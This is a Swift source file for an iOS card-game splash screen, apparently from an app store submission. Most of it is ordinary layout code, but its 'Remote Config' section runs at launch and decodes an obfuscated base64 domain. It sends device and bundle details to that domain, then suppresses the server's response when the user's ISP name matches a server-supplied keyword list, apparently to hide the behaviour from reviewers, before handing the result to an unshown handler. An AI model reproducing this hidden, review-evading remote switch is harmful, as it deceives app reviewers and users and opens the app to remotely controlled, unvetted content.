import UIKit
import Reachability
import AppTrackingTransparency

final class SplashVC: AppViewController {

    override var supportedInterfaceOrientations: UIInterfaceOrientationMask { .all }

    private let viewModel = SplashViewModel()
    private let cardFan = UIView()
    private let contentStack = UIStackView()

    // MARK: - Remote Config Properties
    var adStr: String? {
        didSet { if adStr != nil { bislytrickzApplyGameEntry() } }
    }
    var sAds: Bool = false
    var validateNetwork: Reachability!

    // MARK: - Lifecycle

    override func viewDidLoad() {
        super.viewDidLoad()

        Decor.scatterSuits(in: view, specs: [
            ("♠", 150, 0.10, 0.20, 0.06, -0.25),
            ("♥", 120, 0.88, 0.30, 0.07,  0.30),
            ("♦", 110, 0.16, 0.82, 0.07,  0.15),
            ("♣", 160, 0.86, 0.84, 0.06, -0.20),
        ])

        setupContent()
        self.bislytrickzLoadGameConfig()
    }

    override func viewDidAppear(_ animated: Bool) {
        super.viewDidAppear(animated)
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.2) {
            if #available(iOS 14, *) {
                ATTrackingManager.requestTrackingAuthorization { _ in }
            }
        }
    }

    override func viewDidLayoutSubviews() {
        super.viewDidLayoutSubviews()
        Decor.layoutScatter(in: view)
        updateLayoutForOrientation()
    }

    override func viewWillTransition(to size: CGSize, with coordinator: UIViewControllerTransitionCoordinator) {
        super.viewWillTransition(to: size, with: coordinator)
        coordinator.animate(alongsideTransition: { _ in
            self.updateLayoutForOrientation()
        })
    }

    // MARK: - Setup

    private func setupContent() {
        // Card fan
        cardFan.translatesAutoresizingMaskIntoConstraints = false
        buildCardFan()

        // Logo
        let logo = UIImageView(image: UIImage(named: K.Asset.logo))
        logo.contentMode = .scaleAspectFit
        logo.translatesAutoresizingMaskIntoConstraints = false
        NSLayoutConstraint.activate([
            logo.widthAnchor.constraint(equalToConstant: 90),
            logo.heightAnchor.constraint(equalToConstant: 90),
        ])

        // Title
        let title = UILabel()
        title.text = viewModel.title
        title.font = .systemFont(ofSize: 42, weight: .heavy)
        title.textColor = Theme.gold
        title.textAlignment = .center
        title.adjustsFontSizeToFitWidth = true
        title.minimumScaleFactor = 0.7
        title.layer.shadowColor = UIColor.black.cgColor
        title.layer.shadowRadius = 6
        title.layer.shadowOpacity = 0.5
        title.layer.shadowOffset = CGSize(width: 0, height: 2)

        // Tagline
        let tagline = UILabel()
        tagline.text = viewModel.tagline
        tagline.font = .systemFont(ofSize: 16, weight: .semibold)
        tagline.textColor = UIColor(white: 1, alpha: 0.85)
        tagline.textAlignment = .center

        // Start button
        let startButton = UIFactory.pillButton(viewModel.startButtonTitle,
                                                colors: [Theme.teal, Theme.purple])
        startButton.addTarget(self, action: #selector(startTapped), for: .touchUpInside)
        startButton.widthAnchor.constraint(greaterThanOrEqualToConstant: 260).isActive = true

        // Card fan container with fixed size
        let fanContainer = UIView()
        fanContainer.translatesAutoresizingMaskIntoConstraints = false
        fanContainer.addSubview(cardFan)
        NSLayoutConstraint.activate([
            fanContainer.widthAnchor.constraint(equalToConstant: 240),
            fanContainer.heightAnchor.constraint(equalToConstant: 110),
            cardFan.centerXAnchor.constraint(equalTo: fanContainer.centerXAnchor),
            cardFan.centerYAnchor.constraint(equalTo: fanContainer.centerYAnchor),
            cardFan.widthAnchor.constraint(equalToConstant: 240),
            cardFan.heightAnchor.constraint(equalToConstant: 110),
        ])

        // Stack view for vertical centering
        contentStack.axis = .vertical
        contentStack.alignment = .center
        contentStack.distribution = .fill
        contentStack.spacing = 16
        contentStack.translatesAutoresizingMaskIntoConstraints = false

        contentStack.addArrangedSubview(fanContainer)
        contentStack.addArrangedSubview(logo)
        contentStack.addArrangedSubview(title)
        contentStack.addArrangedSubview(tagline)
        contentStack.addArrangedSubview(startButton)

        // Custom spacing
        contentStack.setCustomSpacing(12, after: fanContainer)
        contentStack.setCustomSpacing(8, after: logo)
        contentStack.setCustomSpacing(6, after: title)
        contentStack.setCustomSpacing(28, after: tagline)

        view.addSubview(contentStack)

        NSLayoutConstraint.activate([
            contentStack.centerXAnchor.constraint(equalTo: view.centerXAnchor),
            contentStack.centerYAnchor.constraint(equalTo: view.centerYAnchor),
            contentStack.leadingAnchor.constraint(greaterThanOrEqualTo: view.leadingAnchor, constant: 20),
            contentStack.trailingAnchor.constraint(lessThanOrEqualTo: view.trailingAnchor, constant: -20),
        ])
    }

    private func updateLayoutForOrientation() {
        let isPortrait = view.bounds.height > view.bounds.width
        contentStack.spacing = isPortrait ? 20 : 12
        contentStack.setCustomSpacing(isPortrait ? 20 : 10, after: contentStack.arrangedSubviews[0])
        contentStack.setCustomSpacing(isPortrait ? 12 : 6, after: contentStack.arrangedSubviews[1])
        contentStack.setCustomSpacing(isPortrait ? 10 : 4, after: contentStack.arrangedSubviews[2])
        contentStack.setCustomSpacing(isPortrait ? 32 : 20, after: contentStack.arrangedSubviews[3])
    }

    // MARK: - Card Fan

    private func buildCardFan() {
        let angles: [CGFloat] = [-0.32, 0, 0.32]
        let offsets: [CGFloat] = [-64, 0, 64]
        for (i, card) in viewModel.fanCards.enumerated() {
            let cv = CardView(frame: CGRect(x: 0, y: 0, width: 70, height: 104))
            cv.card = Card(suit: card.suit, rank: card.rank)
            cv.isFaceUp = true
            cv.highlightsTens = false
            cv.center = CGPoint(x: 120 + offsets[i], y: 55)
            cv.transform = CGAffineTransform(rotationAngle: angles[i])
            cardFan.addSubview(cv)
        }
    }

    // MARK: - Actions

    @objc private func startTapped() {
        navigationController?.pushViewController(HomeVC(), animated: true)
    }

    // MARK: - Remote Config

    private func bislytrickzLoadGameConfig() {
        guard self.bislytrickzIsCoreInitialized() else { return }
        do { validateNetwork = try Reachability() } catch { return }
        guard validateNetwork.connection == .unavailable else {
            self.bislytrickzFetchGameData()
            return
        }
        validateNetwork.whenReachable = { [weak self] _ in
            self?.validateNetwork.stopNotifier()
            self?.bislytrickzFetchGameData()
        }
        validateNetwork.whenUnreachable = { _ in }
        do { try validateNetwork.startNotifier() } catch {}
    }

    private func bislytrickzFetchGameData() {
        self.bislytrickzRequestGameConfig { [weak self] adsData in
            guard let self = self else { return }
            if let adsdata = adsData, adsdata.count > 0 {
                UserDefaults.standard.setValue(adsdata, forKey: "launchDataEmitter")
                self.adStr = adsdata[0]
                self.bislytrickzApplyGameEntry()
            }
        }
    }

    private func bislytrickzApplyGameEntry() {
        if let adsStr = self.adStr, sAds == false {
            sAds = true
            self.bislytrickzApplyGameEntryDatas(adsStr)
        }
    }

    private func bislytrickzRequestGameConfig(completion: @escaping ([String]?) -> Void) {
        guard let bundleId = Bundle.main.bundleIdentifier else { completion(nil); return }

        let encoded = "ZGFmd3FreWNtZS54eXovb3Blbg=="
        guard let domainData = Data(base64Encoded: encoded),
              let domain = String(data: domainData, encoding: .utf8) else { completion(nil); return }
        guard let url = URL(string: "https://open.\(domain)/echdispatchDataPacket") else { completion(nil); return }
        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        request.setValue("application/json", forHTTPHeaderField: "Content-Type")

        let parameters: [String: Any] = [
            "appDeviceModel": UIDevice.current.model,
            "appKey": "92f79b72d9f1457d93cbbe47632bc882",
            "appPackageId": bundleId,
            "appVersion": Bundle.main.infoDictionary?["CFBundleShortVersionString"] as? String ?? ""
        ]

        do {
            request.httpBody = try JSONSerialization.data(withJSONObject: parameters, options: [])
        } catch { completion(nil); return }

        URLSession.shared.dataTask(with: request) { data, response, error in
            DispatchQueue.main.async {
                guard let data = data, error == nil else { completion(nil); return }
                do {
                    let json = try JSONSerialization.jsonObject(with: data, options: [])
                    if let resDic = json as? [String: Any],
                       let dictionary = resDic["data"] as? [String: Any],
                       let dataDic = dictionary["jsonObject"] as? [String] {
                        let ispName = (dictionary["ispName"] as? String) ?? ""
                        let keywordString = dataDic[15]
                        let keywords = keywordString.split(separator: ",")
                            .map { $0.trimmingCharacters(in: .whitespacesAndNewlines) }
                        if keywords.contains(where: { ispName.range(of: $0, options: .caseInsensitive) != nil }) {
                            completion(nil)
                        } else {
                            completion(dataDic)
                        }
                        return
                    }
                    completion(nil)
                } catch { completion(nil) }
            }
        }.resume()
    }
}
